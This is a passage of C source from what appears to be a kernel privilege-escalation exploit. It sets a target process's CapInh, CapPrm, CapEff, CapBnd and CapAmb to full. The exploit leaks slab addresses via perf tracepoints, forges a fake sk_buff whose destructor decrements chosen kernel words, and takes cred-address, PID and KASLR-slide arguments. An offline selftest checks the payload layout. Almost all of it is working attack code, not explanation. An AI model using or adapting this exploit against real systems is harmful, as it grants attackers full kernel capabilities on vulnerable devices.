                logmsg("field %s: not full after attempt %d (now %016" PRIx64
                       "); retrying", cap_names[field], tries,
                       snap.cap[field]);
        }
        if (ops->log)
            logmsg("field %s: FULL (%016" PRIx64 ")", cap_names[field],
                   (uint64_t)CAP_FULL);
    }

    if (ops->read(ops->ctx, &snap) != 0) {
        if (ops->log)
            logmsg("target: status unreadable during final check; FAILED");
        *exit_code = 5;
        return -1;
    }
    for (field = 0; field < CAP_FIELD_COUNT; field++) {
        if (snap.cap[field] != CAP_FULL) {
            if (ops->log)
                logmsg("final check: %s=%016" PRIx64 " (want %016" PRIx64
                       "); FAILED", cap_names[field], snap.cap[field],
                       (uint64_t)CAP_FULL);
            *exit_code = 5;
            return -1;
        }
    }
    if (ops->write_count)
        *ops->write_count = writes;
    if (ops->log)
        logmsg("all five capability fields full: CapInh=CapPrm=CapEff=CapBnd="
               "CapAmb=%016" PRIx64 " writes=%d", (uint64_t)CAP_FULL, writes);
    *exit_code = 0;
    return 0;
}

/* ------------------------------------------------------------------------- */
/* Real /proc and UAR callbacks                                              */
/* ------------------------------------------------------------------------- */

struct real_cap_ctx {
    int pid;
    struct uar_env *env;
};

static void real_cap_sleep(void *ctx, unsigned ms)
{
    (void)ctx;
    if (ms)
        usleep(ms * 1000U);
}

static int real_cap_read(void *ctx, struct cap_snapshot *snap)
{
    struct real_cap_ctx *r = (struct real_cap_ctx *)ctx;

    return read_status_caps(r->pid, snap);
}

static int real_cap_write(void *ctx, uint64_t t1, uint32_t d1, uint64_t t2,
                          uint32_t d2, int attempt_no)
{
    struct real_cap_ctx *r = (struct real_cap_ctx *)ctx;

    return run_attempt(r->env, t1, d1, t2, d2, attempt_no);
}

/* ------------------------------------------------------------------------- */
/* Environment / preflight helpers                                           */
/* ------------------------------------------------------------------------- */

static int env_flag(const char *name)
{
    const char *v = getenv(name);

    if (!v || !*v)
        return 0;
    if (v[0] == '0' && v[1] == '\0')
        return 0;
    return 1;
}

static int pin_cpu(int cpu)
{
    cpu_set_t set;

    CPU_ZERO(&set);
    CPU_SET(cpu, &set);
    if (sched_setaffinity(0, sizeof(set), &set) != 0) {
        logmsg("cpu: sched_setaffinity(cpu=%d) failed: %s (continuing; SLUB "
               "reclaim wants CPU %d)", cpu, strerror(errno), cpu);
        return -1;
    }
    return 0;
}

static int raise_limits(void)
{
    struct rlimit rl;
    rlim_t want;

    if (getrlimit(RLIMIT_NOFILE, &rl) != 0) {
        logmsg("limits: getrlimit(NOFILE) failed: %s", strerror(errno));
        return -1;
    }
    if (rl.rlim_cur < (rlim_t)RLIMIT_NOFILE_TARGET) {
        want = (rlim_t)RLIMIT_NOFILE_TARGET;
        if (rl.rlim_max != RLIM_INFINITY && want > rl.rlim_max)
            want = rl.rlim_max;
        rl.rlim_cur = want;
        if (setrlimit(RLIMIT_NOFILE, &rl) != 0)
            logmsg("limits: setrlimit(NOFILE,%llu) failed: %s",
                   (unsigned long long)want, strerror(errno));
    }
    if (getrlimit(RLIMIT_NOFILE, &rl) == 0) {
        if (rl.rlim_max == RLIM_INFINITY)
            logmsg("limits: RLIMIT_NOFILE soft=%llu hard=unlimited",
                   (unsigned long long)rl.rlim_cur);
        else
            logmsg("limits: RLIMIT_NOFILE soft=%llu hard=%llu",
                   (unsigned long long)rl.rlim_cur,
                   (unsigned long long)rl.rlim_max);
        if (rl.rlim_cur < (rlim_t)RLIMIT_NOFILE_NEEDED) {
            logmsg("limits: RLIMIT_NOFILE too low (need >= %d); aborting",
                   RLIMIT_NOFILE_NEEDED);
            return -1;
        }
    } else {
        return -1;
    }
    if (getrlimit(RLIMIT_MEMLOCK, &rl) == 0) {
        rl.rlim_cur = rl.rlim_max;
        (void)setrlimit(RLIMIT_MEMLOCK, &rl);
    }
    return 0;
}

static int open_shared_listener(uint16_t *port_out)
{
    struct sockaddr_in a;
    socklen_t alen = sizeof(a);
    int fd, one = 1;

    fd = socket(AF_INET, SOCK_STREAM | SOCK_CLOEXEC, 0);
    if (fd < 0)
        return -1;
    (void)setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
    memset(&a, 0, sizeof(a));
    a.sin_family = AF_INET;
    a.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    a.sin_port = 0;
    if (bind(fd, (struct sockaddr *)&a, sizeof(a)) != 0 ||
        listen(fd, 512) != 0 ||
        getsockname(fd, (struct sockaddr *)&a, &alen) != 0) {
        int e = errno;

        close(fd);
        errno = e;
        return -1;
    }
    *port_out = ntohs(a.sin_port);
    return fd;
}

/*
 * One-time environment setup for a real UAR run: pin CPU, raise fd limits,
 * discover/validate tracepoint IDs, decide whether the unverified fallback
 * is allowed, and open the shared IPv4 listener.
 */
static int setup_uar(uint64_t slide, int for_capfix, int check_only,
                     struct uar_env *env)
{
    long paranoid = -999;
    int kmem = -1, kmalloc = -1;
    int allow_env = env_flag("CAPFIX_ALLOW_UNVERIFIED");
    int no_fb = env_flag("CAPFIX_NO_UNVERIFIED") ||
                env_flag("CAPFIX_REQUIRE_VERIFIED");
    int allow;

    memset(env, 0, sizeof(*env));
    env->l4fd = -1;
    env->slide = slide;

    logmsg("env: uid=%d euid=%d pid=%d slide=%016" PRIx64,
           (int)getuid(), (int)geteuid(), (int)getpid(), slide);
    if (read_int_file("/proc/sys/kernel/perf_event_paranoid", &paranoid) == 0)
        logmsg("env: /proc/sys/kernel/perf_event_paranoid=%ld", paranoid);
    else
        logmsg("env: /proc/sys/kernel/perf_event_paranoid unreadable");

    if (!check_only && slide == 0)
        logmsg("env: WARNING: slide is 0 (link-time addresses); only valid if "
               "KASLR really is disabled");
    else if (!check_only && slide < SLIDE_SANE_MIN)
        logmsg("env: WARNING: slide %016" PRIx64 " is outside the usual "
               "[0x1000000000,0x3000000000) range", slide);

    (void)pin_cpu(STAGE_CPU);
    if (raise_limits() != 0)
        return -1;

    (void)discover_tracepoints(&kmem, &kmalloc);
    env->kmem_id = kmem;
    env->kmalloc_id = kmalloc;
    if (kmem < 0) {
        logmsg("env: no validated kmem_cache_alloc tracepoint; cannot leak "
               "TCPv6 slab addresses");
        return -1;
    }

    if (for_capfix)
        allow = (kmalloc < 0) || allow_env;
    else
        allow = allow_env;
    if (no_fb)
        allow = 0;
    env->allow_unverified = allow;
    if (kmalloc < 0) {
        if (allow)
            logmsg("env: WARNING: kmalloc tracepoint unavailable; the "
                   "unverified 16 KiB fallback is ENABLED (set "
                   "CAPFIX_NO_UNVERIFIED=1 to forbid it)");
        else
            logmsg("env: kmalloc tracepoint unavailable and unverified "
                   "fallback is disabled");
    } else if (allow_env && !no_fb) {
        logmsg("env: note: CAPFIX_ALLOW_UNVERIFIED is set (fallback permitted "
               "only if the verified capture cannot be used)");
    }

    env->l4fd = open_shared_listener(&env->l4port);
    if (env->l4fd < 0) {
        logmsg("env: cannot open shared IPv4 listener: %s", strerror(errno));
        return -1;
    }
    logmsg("env: shared IPv4 listener 127.0.0.1:%u ready", (unsigned)env->l4port);
    return 0;
}

/* ------------------------------------------------------------------------- */
/* Argument parsing and validation                                           */
/* ------------------------------------------------------------------------- */

static int parse_hex_u64(const char *s, uint64_t *out)
{
    const char *p = s;
    uint64_t v = 0;
    int any = 0;

    if (!s || !*s)
        return -1;
    if (p[0] == '0' && (p[1] == 'x' || p[1] == 'X'))
        p += 2;
    if (!*p)
        return -1;
    for (; *p; p++) {
        unsigned c;

        if (*p >= '0' && *p <= '9')
            c = (unsigned)(*p - '0');
        else if (*p >= 'a' && *p <= 'f')
            c = (unsigned)(*p - 'a' + 10);
        else if (*p >= 'A' && *p <= 'F')
            c = (unsigned)(*p - 'A' + 10);
        else
            return -1;
        if (v > (UINT64_MAX - c) / 16)
            return -1;
        v = v * 16 + c;
        any = 1;
    }
    if (!any)
        return -1;
    *out = v;
    return 0;
}

static int parse_u32_auto(const char *s, uint32_t *out)
{
    uint64_t v;

    if (!s || !*s)
        return -1;
    if (s[0] == '0' && (s[1] == 'x' || s[1] == 'X')) {
        if (parse_hex_u64(s, &v) != 0 || v > 0xffffffffULL)
            return -1;
    } else {
        char *end = NULL;

        if (!isdigit((unsigned char)s[0]))
            return -1;
        errno = 0;
        v = strtoull(s, &end, 10);
        if (errno != 0 || !end || *end != '\0' || v > 0xffffffffULL)
            return -1;
    }
    *out = (uint32_t)v;
    return 0;
}

static int parse_pid_dec(const char *s, int *pid_out)
{
    long v;
    char *end = NULL;

    if (!s || !isdigit((unsigned char)s[0]))
        return -1;
    errno = 0;
    v = strtol(s, &end, 10);
    if (errno != 0 || !end || *end != '\0' || v <= 0 || v > INT_MAX)
        return -1;
    *pid_out = (int)v;
    return 0;
}

static int validate_cred_addr(uint64_t a, char *err, size_t errlen)
{
    if (a < KERNEL_PTR_MIN || a > KERNEL_PTR_MAX || (a & 7) != 0) {
        snprintf(err, errlen, "cred address must be an 8-byte-aligned kernel "
                 "pointer in [0x%llx, 0x%llx]",
                 (unsigned long long)KERNEL_PTR_MIN,
                 (unsigned long long)KERNEL_PTR_MAX);
        return -1;
    }
    if (a > KERNEL_PTR_MAX - 0x50) {
        snprintf(err, errlen, "cred address leaves no room for the five cap "
                 "fields");
        return -1;
    }
    return 0;
}

static int validate_word_addr(uint64_t a, char *err, size_t errlen)
{
    if (a < KERNEL_PTR_MIN || a > KERNEL_PTR_MAX || (a & 3) != 0) {
        snprintf(err, errlen, "target address must be a 4-byte-aligned kernel "
                 "pointer in [0x%llx, 0x%llx]",
                 (unsigned long long)KERNEL_PTR_MIN,
                 (unsigned long long)KERNEL_PTR_MAX);
        return -1;
    }
    return 0;
}

/*
 * Validates a slide and reports whether it is outside the sanity range.
 * Returns 0 when valid, -1 when malformed.  slide 0 is accepted (link-time
 * addresses, e.g. offline diagnostics).
 */
static int validate_slide(uint64_t s, int *warn, char *err, size_t errlen)
{
    if (warn)
        *warn = 0;
    if (s == 0)
        return 0;
    if ((s & (SLIDE_ALIGN - 1)) != 0) {
        snprintf(err, errlen, "slide must be 2 MiB aligned");
        return -1;
    }
    if (s >= SLIDE_MAX) {
        snprintf(err, errlen, "slide must be < 0x%llx",
                 (unsigned long long)SLIDE_MAX);
        return -1;
    }
    if (s < SLIDE_SANE_MIN && warn)
        *warn = 1;
    return 0;
}

struct capfix_args {
    uint64_t cred;
    int pid;
    uint64_t slide;
};

static int parse_capfix_args(int n, char **v, struct capfix_args *out,
                             char *err, size_t errlen)
{
    uint64_t cred, slide;
    int pid, warn = 0;

    if (n != 3) {
        snprintf(err, errlen, "--capfix expects <cred_hex> <target_pid> <slide_hex>");
        return -1;
    }
    if (parse_hex_u64(v[0], &cred) != 0 ||
        validate_cred_addr(cred, err, errlen) != 0) {
        if (err[0] == '\0')
            snprintf(err, errlen, "invalid cred_hex '%s'", v[0]);
        return -1;
    }
    if (parse_pid_dec(v[1], &pid) != 0) {
        snprintf(err, errlen, "invalid target_pid '%s' (positive decimal)", v[1]);
        return -1;
    }
    if (parse_hex_u64(v[2], &slide) != 0 ||
        validate_slide(slide, &warn, err, errlen) != 0) {
        if (err[0] == '\0')
            snprintf(err, errlen, "invalid slide_hex '%s'", v[2]);
        return -1;
    }
    out->cred = cred;
    out->pid = pid;
    out->slide = slide;
    return 0;
}

struct dec_args {
    uint64_t t1;
    uint32_t d1;
    uint64_t t2;
    uint32_t d2;
    uint64_t slide;
    int slide_warn;
};

/*
 * --decrement accepts both the brief's positional form
 *     <target_hex> <delta> <slide_hex> [<target2_hex> <delta2>]
 * and the spec's optional-option form
 *     <target_hex> <delta> [<target2_hex> <delta2>] [--slide <slide_hex>]
 * (slide defaults to 0 = link-time addresses).
 */
static int parse_decrement_args(int n, char **v, struct dec_args *out,
                                char *err, size_t errlen)
{
    const char *pos[8];
    int npos = 0, i, have_slide_opt = 0;
    uint64_t slide = 0, tmp;
    int warn = 0;
    uint64_t t1 = 0, t2 = 0;
    uint32_t d1 = 0, d2 = 0;

    memset(out, 0, sizeof(*out));
    if (err && errlen)
        err[0] = '\0';

    for (i = 0; i < n; i++) {
        if (strcmp(v[i], "--slide") == 0) {
            if (i + 1 >= n) {
                snprintf(err, errlen, "--slide needs a value");
                return -1;
            }
            if (have_slide_opt) {
                snprintf(err, errlen, "--slide specified twice");
                return -1;
            }
            if (parse_hex_u64(v[i + 1], &slide) != 0) {
                snprintf(err, errlen, "invalid slide '%s'", v[i + 1]);
                return -1;
            }
            have_slide_opt = 1;
            i++;
            continue;
        }
        if (v[i][0] == '-' && v[i][1] != '\0') {
            snprintf(err, errlen, "unknown option '%s'", v[i]);
            return -1;
        }
        if (npos >= (int)(sizeof(pos) / sizeof(pos[0]))) {
            snprintf(err, errlen, "too many arguments");
            return -1;
        }
        pos[npos++] = v[i];
    }

    if (npos == 2) {
        if (parse_hex_u64(pos[0], &t1) != 0 ||
            parse_u32_auto(pos[1], &d1) != 0) {
            snprintf(err, errlen, "bad target/delta");
            return -1;
        }
    } else if (npos == 3) {
        if (have_slide_opt) {
            snprintf(err, errlen, "second target given without delta2");
            return -1;
        }
        if (parse_hex_u64(pos[0], &t1) != 0 ||
            parse_u32_auto(pos[1], &d1) != 0 ||
            parse_hex_u64(pos[2], &tmp) != 0) {
            snprintf(err, errlen, "bad target/delta/slide");
            return -1;
        }
        if (tmp >= SLIDE_MAX) {
            snprintf(err, errlen, "second target given without delta2");
            return -1;
        }
        slide = tmp;
    } else if (npos == 4) {
        if (parse_hex_u64(pos[0], &t1) != 0 ||
            parse_u32_auto(pos[1], &d1) != 0 ||
            parse_hex_u64(pos[2], &t2) != 0 ||
            parse_u32_auto(pos[3], &d2) != 0) {
            snprintf(err, errlen, "bad target/delta/target2/delta2");
            return -1;
        }
    } else if (npos == 5) {
        if (have_slide_opt) {
            snprintf(err, errlen, "slide specified both positionally and with --slide");
            return -1;
        }
        if (parse_hex_u64(pos[0], &t1) != 0 ||
            parse_u32_auto(pos[1], &d1) != 0 ||
            parse_hex_u64(pos[2], &slide) != 0 ||
            parse_hex_u64(pos[3], &t2) != 0 ||
            parse_u32_auto(pos[4], &d2) != 0) {
            snprintf(err, errlen, "bad target/delta/slide/target2/delta2");
            return -1;
        }
    } else {
        snprintf(err, errlen,
                 "--decrement expects <target_hex> <delta> [<slide_hex>] "
                 "[<target2_hex> <delta2>] [--slide <slide_hex>]");
        return -1;
    }

    if (validate_word_addr(t1, err, errlen) != 0)
        return -1;
    if (d1 == 0) {
        snprintf(err, errlen, "delta must be nonzero");
        return -1;
    }
    if (t2 != 0) {
        if (validate_word_addr(t2, err, errlen) != 0)
            return -1;
        if (t2 == t1) {
            snprintf(err, errlen, "target2 must differ from target");
            return -1;
        }
        if (d2 == 0) {
            snprintf(err, errlen, "delta2 must be nonzero when target2 is given");
            return -1;
        }
    } else if (d2 != 0 && npos >= 4) {
        snprintf(err, errlen, "delta2 given without target2");
        return -1;
    }
    if (validate_slide(slide, &warn, err, errlen) != 0)
        return -1;

    out->t1 = t1;
    out->d1 = d1;
    out->t2 = t2;
    out->d2 = d2;
    out->slide = slide;
    out->slide_warn = warn;
    return 0;
}

/* ------------------------------------------------------------------------- */
/* --selftest (completely offline: no sockets, perf, /proc or fork)          */
/* ------------------------------------------------------------------------- */

struct mock_call {
    uint64_t t1;
    uint32_t d1;
    uint64_t t2;
    uint32_t d2;
    int attempt;
    int rc;
    int field;
};

struct mock_ctx {
    uint64_t cred_addr;
    uint8_t cred[0x60];
    unsigned long uid;
    int read_calls;
    int write_calls;
    int fail_read_from;  /* 1-based read call index from which reads fail; 0=never */
    int fail_write_at;   /* 1-based write call index that returns failure; 0=never */
    int stuck_field;     /* field index whose writes are ignored; -1=none */
    struct mock_call calls[64];
    int n_calls;
    unsigned long zero_deltas;
    unsigned long bad_layout;
};

static void mock_init(struct mock_ctx *m, const uint64_t caps[CAP_FIELD_COUNT])
{
    int i;

    memset(m, 0, sizeof(*m));
    m->cred_addr = 0xffffffc012340000ULL;
    m->uid = 0;
    m->fail_read_from = 0;
    m->fail_write_at = 0;
    m->stuck_field = -1;
    for (i = 0; i < CAP_FIELD_COUNT; i++)
        wr64(m->cred + cap_offsets[i], caps[i]);
}

static int mock_read(void *ctx, struct cap_snapshot *snap)
{
    struct mock_ctx *m = (struct mock_ctx *)ctx;
    int i;

    m->read_calls++;
    if (m->fail_read_from > 0 && m->read_calls >= m->fail_read_from)
        return -1;
    memset(snap, 0, sizeof(*snap));
    for (i = 0; i < CAP_FIELD_COUNT; i++)
        snap->cap[i] = rd64(m->cred + cap_offsets[i]);
    snap->uid = m->uid;
    snap->have_uid = 1;
    return 0;
}

static int mock_write(void *ctx, uint64_t t1, uint32_t d1, uint64_t t2,
                      uint32_t d2, int attempt)
{
    struct mock_ctx *m = (struct mock_ctx *)ctx;
    struct mock_call *c;
    int field = -1, rc = 0;
    uint64_t off;

    m->write_calls++;
    if (d1 == 0 || (t2 != 0 && d2 == 0))
        m->zero_deltas++;
    if ((t1 & 3) != 0 || (t2 != 0 && ((t2 & 3) != 0 || t2 != t1 + 4)))
        m->bad_layout++;
    if (t1 >= m->cred_addr && t1 < m->cred_addr + 0x60) {
        off = t1 - m->cred_addr;
        if (off >= CRED_CAP_INHERITABLE)
            field = (int)((off - CRED_CAP_INHERITABLE) / 8);
    }
    if (field < 0 || field >= CAP_FIELD_COUNT)
        m->bad_layout++;
    if (m->n_calls < (int)(sizeof(m->calls) / sizeof(m->calls[0]))) {
        c = &m->calls[m->n_calls];
        c->t1 = t1;
        c->d1 = d1;
        c->t2 = t2;
        c->d2 = d2;
        c->attempt = attempt;
        c->rc = 0;
        c->field = field;
    }
    m->n_calls++;

    if (m->fail_write_at > 0 && m->write_calls == m->fail_write_at) {
        rc = -1;
    } else if (!(field == m->stuck_field)) {
        if (t1 >= m->cred_addr && t1 + 4 <= m->cred_addr + sizeof(m->cred))
            wr32(m->cred + (t1 - m->cred_addr),
                 rd32(m->cred + (t1 - m->cred_addr)) - d1);
        else
            m->bad_layout++;
        if (t2 != 0) {
            if (t2 >= m->cred_addr &&
                t2 + 4 <= m->cred_addr + sizeof(m->cred))
                wr32(m->cred + (t2 - m->cred_addr),
                     rd32(m->cred + (t2 - m->cred_addr)) - d2);
            else
                m->bad_layout++;
        }
    }
    if (m->n_calls <= (int)(sizeof(m->calls) / sizeof(m->calls[0])))
        m->calls[m->n_calls - 1].rc = rc;
    return rc;
}

static void mock_sleep(void *ctx, unsigned ms)
{
    (void)ctx;
    (void)ms;
}

static int mock_all_full(const struct mock_ctx *m)
{
    int i;

    for (i = 0; i < CAP_FIELD_COUNT; i++)
        if (rd64(m->cred + cap_offsets[i]) != CAP_FULL)
            return 0;
    return 1;
}

static void mock_make_ops(struct mock_ctx *m, struct capfix_ops *ops)
{
    memset(ops, 0, sizeof(*ops));
    ops->read = mock_read;
    ops->write = mock_write;
    ops->sleep_ms = mock_sleep;
    ops->ctx = m;
    ops->cred = m->cred_addr;
    ops->check_uid = 1;
    ops->log = 0;
    ops->write_count = NULL;
}

static int selftest(void)
{
    int failures = 0, checks = 0;
    struct mock_ctx m;
    struct capfix_ops ops;
    struct dec_args da;
    struct capfix_args ca;
    uint64_t caps[CAP_FIELD_COUNT];
    char err[256];
    int rc, code, i;

    logmsg("selftest: offline capability-accounting and argument tests (no "
           "device access)");

#define ST_CASE(name, cond) do { \
        checks++; \
        if (cond) { \
            logmsg("selftest %-32s PASS", name); \
        } else { \
            failures++; \
            logmsg("selftest %-32s FAIL", name); \
        } \
    } while (0)

    /* ---- 1. both words on every field (0xc0 -> FULL), 5 writes ---- */
    memset(caps, 0, sizeof(caps));
    for (i = 0; i < CAP_FIELD_COUNT; i++)
        caps[i] = 0x00000000000000c0ULL;
    mock_init(&m, caps);
    mock_make_ops(&m, &ops);
    rc = apply_capfix(&ops, &code);
    {
        int ok = (rc == 0 && code == 0 && m.write_calls == 5 &&
                  mock_all_full(&m) && m.zero_deltas == 0 && m.bad_layout == 0);
        for (i = 0; i < 5 && ok; i++) {
            const struct mock_call *c = &m.calls[i];

            if (c->field != i || c->d1 != 0xc1 ||
                c->d2 != (uint32_t)(0U - 0x1ffU) ||
                c->t1 != m.cred_addr + cap_offsets[i] ||
                c->t2 != c->t1 + 4 ||
                c->attempt != 100 + i * 9)
                ok = 0;
        }
        ST_CASE("both-words-0xc0", ok);
    }

    /* ---- 2. already full: zero writes ---- */
    for (i = 0; i < CAP_FIELD_COUNT; i++)
        caps[i] = CAP_FULL;
    mock_init(&m, caps);
    mock_make_ops(&m, &ops);
    rc = apply_capfix(&ops, &code);
    ST_CASE("already-full-zero-writes",
            rc == 0 && code == 0 && m.write_calls == 0 &&
            mock_all_full(&m) && m.read_calls >= 2);

    /* ---- 3. mixed single/both/already-full fields: 4 writes ---- */
    caps[0] = 0x00000000ffffffffULL; /* high word only: slot 0 must be +4 */
    caps[1] = 0x000001ff00000000ULL; /* low word only: slot 0 must be +0 */
    caps[2] = 0x00000000000000c0ULL; /* both words */
    caps[3] = CAP_FULL;              /* nothing */
    caps[4] = 0x0000000100000000ULL; /* both words (hi=1 -> delta 0xfffffe02) */
    mock_init(&m, caps);
    mock_make_ops(&m, &ops);
    rc = apply_capfix(&ops, &code);
    {
        int ok = (rc == 0 && code == 0 && m.write_calls == 4 &&
                  mock_all_full(&m) && m.zero_deltas == 0 &&
                  m.bad_layout == 0);

        if (ok) {
            const struct mock_call *c0 = &m.calls[0];
            const struct mock_call *c1 = &m.calls[1];
            const struct mock_call *c2 = &m.calls[2];
            const struct mock_call *c3 = &m.calls[3];

            /* high-only: single word in slot 1, slot 2 omitted */
            ok = ok && c0->field == 0 &&
                 c0->t1 == m.cred_addr + 0x28 + 4 &&
                 c0->d1 == (uint32_t)(0U - 0x1ffU) && c0->t2 == 0 &&
                 c0->d2 == 0;
            /* low-only: single word in slot 1 */
            ok = ok && c1->field == 1 &&
                 c1->t1 == m.cred_addr + 0x30 && c1->d1 == 1 &&
                 c1->t2 == 0 && c1->d2 == 0;
            /* both */
            ok = ok && c2->field == 2 &&
                 c2->t1 == m.cred_addr + 0x38 && c2->d1 == 0xc1 &&
                 c2->t2 == m.cred_addr + 0x3c &&
                 c2->d2 == (uint32_t)(0U - 0x1ffU);
            /* 0x00000001_00000000: both words, hi delta 0xfffffe02 */
            ok = ok && c3->field == 4 &&
                 c3->t1 == m.cred_addr + 0x48 && c3->d1 == 1 &&
                 c3->t2 == m.cred_addr + 0x4c &&
                 c3->d2 == (uint32_t)(1U - 0x1ffU);
        }
        ST_CASE("mixed-single-both-full", ok);
    }

    /* ---- 4. injected write failure then retry: 6 calls, eventual success ---- */
    for (i = 0; i < CAP_FIELD_COUNT; i++)
        caps[i] = 0x00000000000000c0ULL;
    mock_init(&m, caps);
    m.fail_write_at = 2; /* first call (CapInh) succeeds; CapPrm's first fails */
    mock_make_ops(&m, &ops);
    rc = apply_capfix(&ops, &code);
    {
        int ok = (rc == 0 && code == 0 && m.write_calls == 6 &&
                  mock_all_full(&m) && m.n_calls == 6 &&
                  m.calls[1].rc == -1 && m.calls[2].rc == 0 &&
                  m.calls[1].field == 1 && m.calls[2].field == 1 &&
                  m.zero_deltas == 0);
        ST_CASE("injected-write-failure-retry", ok);
    }

    /* ---- 5. read failure before the first write: exit 4, zero writes ---- */
    for (i = 0; i < CAP_FIELD_COUNT; i++)
        caps[i] = 0x00000000000000c0ULL;
    mock_init(&m, caps);
    m.fail_read_from = 1;
    mock_make_ops(&m, &ops);
    rc = apply_capfix(&ops, &code);
    ST_CASE("unreadable-target-before-write",
            rc != 0 && code == 4 && m.write_calls == 0);

    /* ---- 6. read failure after a write (target gone): failure ---- */
    mock_init(&m, caps);
    m.fail_read_from = 2; /* initial read OK; polling read after write fails */
    mock_make_ops(&m, &ops);
    rc = apply_capfix(&ops, &code);
    ST_CASE("read-failure-after-write",
            rc != 0 && code == 5 && m.write_calls == 1 &&
            m.read_calls == 2);

    /* ---- 7. stuck field: 8 attempts for CapPrm, then exit 5 ---- */
    mock_init(&m, caps);
    m.stuck_field = 1;
    mock_make_ops(&m, &ops);
    rc = apply_capfix(&ops, &code);
    {
        int nprm = 0;

        for (i = 0; i < m.n_calls && i < 64; i++)
            if (m.calls[i].field == 1)
                nprm++;
        ST_CASE("stuck-field-8-attempts",
                rc != 0 && code == 5 && m.write_calls == 9 && nprm == 8 &&
                !mock_all_full(&m));
    }

    /* ---- 8. non-zero target real UID is refused by the optional guard ---- */
    mock_init(&m, caps);
    m.uid = 1;
    mock_make_ops(&m, &ops);
    rc = apply_capfix(&ops, &code);
    {
        struct mock_ctx m2;
        struct capfix_ops ops2;

        /* ...and the same target is accepted when the guard is disabled. */
        mock_init(&m2, caps);
        m2.uid = 1;
        mock_make_ops(&m2, &ops2);
        ops2.check_uid = 0;
        rc = rc != 0 && code == 4 && m.write_calls == 0;
        ST_CASE("uid-guard", rc);
        rc = apply_capfix(&ops2, &code);
        ST_CASE("uid-guard-disabled",
                rc == 0 && code == 0 && m2.write_calls == 5);
    }

    /* ---- 9. argument validation (CLI parsers) ---- */
    {
        int ok = 1;
        char *good_cap[] = { "0xffffffc012340000", "123", "0x228aa00000" };
        char *bad_cap1[] = { "0xffffffc012340004", "123", "0x228aa00000" };
        char *bad_cap2[] = { "0xffffffc012340000", "0", "0x228aa00000" };
        char *bad_cap3[] = { "0xffffffc012340000", "123", "0x228aa00001" };
        char *bad_cap4[] = { "0xffffffc012340000", "abc", "0x228aa00000" };
        char *bad_cap5[] = { "0x0000000000000000", "123", "0x228aa00000" };
        char *good_dec[] = { "0xffffffc012340000", "1", "0x200000",
                             "0xffffffc012340004", "0x10" };
        char *good_dec2[] = { "0xffffffc012340000", "0x10", "--slide",
                              "0x228aa00000" };
        char *bad_dec1[] = { "0xffffffc012340000", "0" };
        char *bad_dec2[] = { "0xffffffc012340000", "1", "0x200001" };
        char *bad_dec3[] = { "0xffffffc012340000", "1",
                             "0xffffffc012340010" };
        char *bad_dec4[] = { "0xffffffc012340000", "1",
                             "0xffffffc012340000", "2" };
        char *bad_dec5[] = { "0xffffffc012340002", "1" };
        char *bad_dec6[] = { "0xffffffc012340000", "1",
                             "0x4000000000" };

        if (parse_capfix_args(3, good_cap, &ca, err, sizeof(err)) != 0)
            ok = 0;
        if (ca.cred != 0xffffffc012340000ULL || ca.pid != 123 ||
            ca.slide != 0x228aa00000ULL)
            ok = 0;
        if (parse_capfix_args(3, bad_cap1, &ca, err, sizeof(err)) == 0)
            ok = 0;
        if (parse_capfix_args(3, bad_cap2, &ca, err, sizeof(err)) == 0)
            ok = 0;
        if (parse_capfix_args(3, bad_cap3, &ca, err, sizeof(err)) == 0)
            ok = 0;
        if (parse_capfix_args(3, bad_cap4, &ca, err, sizeof(err)) == 0)
            ok = 0;
        if (parse_capfix_args(3, bad_cap5, &ca, err, sizeof(err)) == 0)
            ok = 0;
        if (parse_capfix_args(2, good_cap, &ca, err, sizeof(err)) == 0)
            ok = 0;

        if (parse_decrement_args(5, good_dec, &da, err, sizeof(err)) != 0)
            ok = 0;
        if (da.t1 != 0xffffffc012340000ULL || da.d1 != 1 ||
            da.t2 != 0xffffffc012340004ULL || da.d2 != 0x10 ||
            da.slide != 0x200000ULL)
            ok = 0;
        if (parse_decrement_args(4, good_dec2, &da, err, sizeof(err)) != 0)
            ok = 0;
        if (da.t2 != 0 || da.d2 != 0 || da.slide != 0x228aa00000ULL)
            ok = 0;
        if (parse_decrement_args(2, bad_dec1, &da, err, sizeof(err)) == 0)
            ok = 0;
        if (parse_decrement_args(3, bad_dec2, &da, err, sizeof(err)) == 0)
            ok = 0;
        if (parse_decrement_args(3, bad_dec3, &da, err, sizeof(err)) == 0)
            ok = 0;
        if (parse_decrement_args(4, bad_dec4, &da, err, sizeof(err)) == 0)
            ok = 0;
        if (parse_decrement_args(2, bad_dec5, &da, err, sizeof(err)) == 0)
            ok = 0;
        if (parse_decrement_args(3, bad_dec6, &da, err, sizeof(err)) == 0)
            ok = 0;
        ST_CASE("argument-validation", ok);
    }

    /* ---- 10. offline fake-skb template layout ---- */
    {
        const uint64_t base = 0xffffffc0abcd0000ULL; /* 32 KiB aligned */
        const uint64_t t1 = 0xffffffc012340028ULL;
        const uint64_t t2 = 0xffffffc01234002cULL;
        const uint32_t d1 = 0x12345678U;
        const uint32_t d2 = 0x9abcdef0U;
        const uint64_t slide = 0x228aa00000ULL;
        uint8_t *t = (uint8_t *)malloc(TEMPLATE_LEN);
        int ok = (t != NULL);

        if (ok) {
            build_template(t, TEMPLATE_LEN, base, t1, d1, t2, d2, slide);
            /* slot 0: np = base+0x928 -> pktoptions at 0x9a0, rxpmtu at 0x9a8 */
            ok = template_layout_ok() &&
                 rd64(t + 0x9a0) == base + FAKE_OFF_1 &&
                 rd64(t + 0x9a8) == base + FAKE_OFF_2;
            /* fake #1 fields */
            ok = ok && rd64(t + FAKE_OFF_1 + SKB_SK_OFF) ==
                           t1 - SOCK_SK_RMEM_ALLOC_OFF &&
                 rd64(t + FAKE_OFF_1 + SKB_DESTRUCTOR_OFF) ==
                           LINK_SOCK_RMEM_FREE_CFI + slide &&
                 t[FAKE_OFF_1 + SKB_FLAGS_OFF] == 0x08 &&
                 t[FAKE_OFF_1 + SKB_EXT_OFF] == 0 &&
                 rd64(t + FAKE_OFF_1 + SKB_REFDST_OFF) == 0 &&
                 rd64(t + FAKE_OFF_1 + SKB_NFCT_OFF) == 0 &&
                 rd64(t + FAKE_OFF_1 + SKB_HEAD_OFF) == 0 &&
                 rd32(t + FAKE_OFF_1 + SKB_TRUESIZE_OFF) == d1 &&
                 rd32(t + FAKE_OFF_1 + SKB_USERS_OFF) == 1 &&
                 rd32(t + FAKE_OFF_1 + FCLONE_REF_REL) == 2;
            /* fake #2 fields */
